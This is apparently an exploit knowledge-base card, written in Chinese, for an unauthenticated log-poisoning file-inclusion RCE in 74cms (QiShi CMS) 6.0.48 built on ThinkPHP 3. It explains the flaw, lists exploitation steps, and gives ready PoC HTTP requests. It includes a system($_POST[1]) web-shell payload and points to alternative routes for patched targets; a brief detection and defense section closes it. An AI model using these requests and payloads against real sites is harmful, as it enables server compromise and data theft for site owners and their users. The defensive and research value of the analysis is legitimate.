---
id: web-php-framework-74cms-assign-resume-tpl-fetch-e-log-poison-include-rce
title: 骑士CMS 6.0.48 前台 assign_resume_tpl：tpl 传非文件让 fetch 的 E() 把 payload 写进 Runtime 日志，再包含日志执行 PHP（任意文件包含 RCE）
type: scenario
domain: web
path: web/php/framework
technique: 74cms-assign-resume-tpl-fetch-template-not-exist-e-log-poison-include-rce
tags:
- php
- 74cms
- qishicms
- thinkphp
- thinkphp3
- cms
- file-inclusion
- log-poisoning
- template
- rce
cve: []
severity: critical
confidence: high
affected_versions: 骑士CMS 6.0.48
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V967
  verified_at: '2026-11-18T09:29:20+08:00'
  notes: 已对照原文全文与39张图核对：MODULE_DENY_LIST 禁 common 但 Home 控制器继承 BaseController 可调 assign_resume_tpl（图04-10）、parseTemplate is_file 直返+compiler 缓存+Storage::load include（图14-25）、ob_start/ob_get_clean 吞回显需 ob_flush（图29-32）、fetch E() 异常把 tpl 写入 Runtime/Logs（图33-36，日志行与卡内 payload 一致）、GET 会 URL 编码故用 POST（图34）、包含日志 20_12_02.log 回显 phpinfo（图37）。版本 6.0.48 为原文明确标注。修正 yymmdd→yy_mm_dd 占位符。未复现。
url: /docs/web/php/framework/web-php-framework-74cms-assign-resume-tpl-fetch-e-log-poison-include-rce/
draft: false
kb_aliases:
- 骑士CMS 6.0.48 任意文件包含
- 74cms assign_resume_tpl 日志投毒
- fetch 模板不存在 E() 写日志
- Runtime/Logs 日志包含
- ThinkPHP 模板缓存包含
---

## 一句话结论

骑士CMS 6.0.48 的 `BaseController::assign_resume_tpl($variable,$tpl)` 可经前台任意继承控制器调用，`$tpl` 原样进入 `View::fetch()`：`$tpl` 为服务器上已存在文件时被当作模板编译成缓存 PHP 并 include（任意文件包含执行）；`$tpl` 不是文件时，`fetch()` 抛出的“模板不存在”异常会把攻击者可控的 `$tpl` 字符串写进 `data/Runtime/Logs/Home/<日期>.log`，第二步再把该日志文件作为 `$tpl` 传入，日志里的 PHP 代码随模板编译执行，构成无需登录的 RCE 链。

## 原理

- **入口方法可跨控制器调用**：`Application/Common/Controller/BaseController.class.php` 中 `assign_resume_tpl($variable,$tpl)` 先遍历 `$variable` 逐个 `assign($key,$value)`，再 `return $this->fetch($tpl);`。common 模块位于 `Think\Dispatcher` 的 `MODULE_DENY_LIST` 中（`in_array(MODULE_NAME, C('MODULE_DENY_LIST'))` 时抛“无法加载模块:Common”），不能 `m=common` 直接访问；但 Home 等模块的控制器（`IndexController extends FrontendController extends BaseController`）都继承该方法，`?m=home&c=index&a=assign_resume_tpl` 即可从外部调用并控制参数。
- **任意已存在文件被当模板编译包含**：`View::fetch` 在 `$content` 为空时先 `$templateFile = $this->parseTemplate($templateFile)`；`parseTemplate` 开头 `if (is_file($template)) return $template;` 会把任何已存在文件原样返回（不限制模板目录、不限制 `.html`）。随后 `Hook::listen('view_parse',$params)` 触发 `ParseTemplateBehavior` → `Template::fetch` → `compiler()`：把文件内容编译为 PHP、在头部拼接 `<?php if (!defined('THINK_PATH')) exit();`、`strip_whitespace` 压缩，再由 `Storage::put` 写入 `data/Runtime/Cache/Home/<md5>.php`，最后 `Storage::load` → `File::load` 执行 `extract($vars, EXTR_OVERWRITE); include $filename;`。编译只做标签解析和空白/注释处理，文件中原生的 `<?php ... ?>` 标签被保留，因此被包含即执行。
- **fetch 输出被缓冲**：`fetch()` 在 `Hook::listen('view_parse')` 之前 `ob_start()`、之后 `ob_get_clean()`，payload 的直接输出被取走丢弃，所以 `phpinfo()` 这类只输出的 payload 在页面上无回显；payload 内调用 `ob_flush()` 把当前缓冲区刷到上层输出即可回显。
- **日志投毒**：`$tpl` 不是已存在文件时，`fetch` 执行 `if (!is_file($templateFile)) E(L('_TEMPLATE_NOT_EXIST_').':'.$templateFile);`；`E()` 抛出的异常消息携带完整 `$templateFile`（`parseTemplate` 会补上模板目录前缀和 `.html` 后缀，形如 `./Application/Home/View/default/Base/<payload>.html`），ThinkPHP 日志把异常以 `ERR: 模板不存在:...` 写入 `data/Runtime/Logs/<模块>/<yy_mm_dd>.log`。PHP 标签在日志纯文本中依旧合法，第二步把日志文件路径当 `$tpl` 传入（`is_file` 为真，走上面的编译包含），日志中的 payload 即被执行。
- **为什么用 POST**：GET 参数值写入日志时会被 URL 编码（`<?php` 变成 `%3C%3Fphp`），标签失效；POST 表单值原样落入日志。

## 触发条件

- 骑士CMS 6.0.48（原文标注的受影响版本），common 模块被禁但 BaseController 的 public 方法可经其它模块控制器继承调用。
- 应用将异常信息写入 Runtime 日志（ThinkPHP 调试/日志记录开启，开发调试配置下默认成立），`data/Runtime/Logs/` 可写。
- 模板缓存目录 `data/Runtime/Cache/` 可写（默认成立）。
- 前台未授权可达，无需上传点。

## 利用步骤

1. 确认入口：请求 `index.php?m=home&c=index&a=assign_resume_tpl&variable=1&tpl=...`，若不像 `m=common` 那样报“无法加载模块:Common”，说明已进入 BaseController 方法。
2. 投毒日志：POST 发送 `variable=1&tpl=<?php phpinfo(); ob_flush();?>`。`$tpl` 不是文件 → `fetch` 抛 E() → 当天日志 `data/Runtime/Logs/Home/<yy_mm_dd>.log` 出现 `ERR: 模板不存在:./Application/Home/View/default/Base/<?php phpinfo(); ob_flush();?>.html`。
3. 包含日志：请求 `?m=home&c=index&a=assign_resume_tpl&variable=1&tpl=data/Runtime/Logs/Home/<yy_mm_dd>.log`（相对 74cms 根目录），日志文件作为模板被编译、写缓存并 include，`phpinfo` 经 `ob_flush` 在页面回显。
4. 将 payload 换成执行类代码（`<?php system($_POST[1]); ob_flush();?>` 等）后重复第 2、3 步即可命令执行/写 shell。

## PoC

```http
POST /74cms/index.php?m=home&c=index&a=assign_resume_tpl HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

variable=1&tpl=<?php phpinfo(); ob_flush();?>
```

```http
GET /74cms/index.php?m=home&c=index&a=assign_resume_tpl&variable=1&tpl=data/Runtime/Logs/Home/201202.log HTTP/1.1
Host: target
```

说明：日志文件名按当天日期（如 2020-12-02 → `20_12_02.log`，示例用 201202 占位需按实际日期替换）；`tpl` 用相对路径，相对 PHP 进程工作目录（74cms 根）。执行类 payload 建议保留 `ob_flush()`，否则输出被 fetch 的 `ob_get_clean` 吞掉。

## 变体与关联

- [[web-php-framework-thinkphp32-parse-template-isfile-uploaded-image-rce]]：同一 `assign_resume_tpl` 入口的图片马变体（基础版，上传 PNG 当模板）；本卡是 6.0.48 的日志投毒变体，payload 来源与请求序列不同。
- [[web-php-framework-thinkphp32-assign-filename-extract-overwrite-include]]、[[web-php-file-inclusion-thinkphp32-empty-display-runtime-log-include]]：TP3.2 其它变量覆盖/日志包含手法，可作为本入口被改动时的替代思路。
- 官方补丁分析：`fetch` 处去掉 E() 消息中的 `$templateFile` 只能堵住日志投毒；`assign_resume_tpl` 仍接受任意文件路径，若攻击者能通过其它途径（上传、备份、其它日志）在服务器任意文件里写入 PHP 代码，包含原语仍在。BaseController 新增的 `parseTemplate + is_file` 前置校验只拦截“tpl 不是文件”的投毒步骤。
- 文中图片上传路线失败（ThinkImage GD 二次渲染破坏 payload、`uniqid()` 生成的文件名不可猜），本链因此依赖日志文件。

## 检测与防御

- 检测：前台出现 `a=assign_resume_tpl` 且 `tpl` 含 `<?php`/`<?=` 或指向 `data/Runtime/Logs/`；`data/Runtime/Logs/` 中出现带 PHP 标签的 ERR 行；`data/Runtime/Cache/` 下缓存文件包含日志文本或 PHP 标签。
- 防御：升级到官方修复版本（两处补丁：E() 消息不带 `$templateFile`、assign_resume_tpl 前置 is_file 校验）；禁止用户输入进入 `fetch/display` 的模板参数；Runtime 目录禁止 Web 访问；生产环境关闭调试日志/异常详情；WAF 拦截 `tpl` 参数中的 PHP 标签与 Runtime 路径。
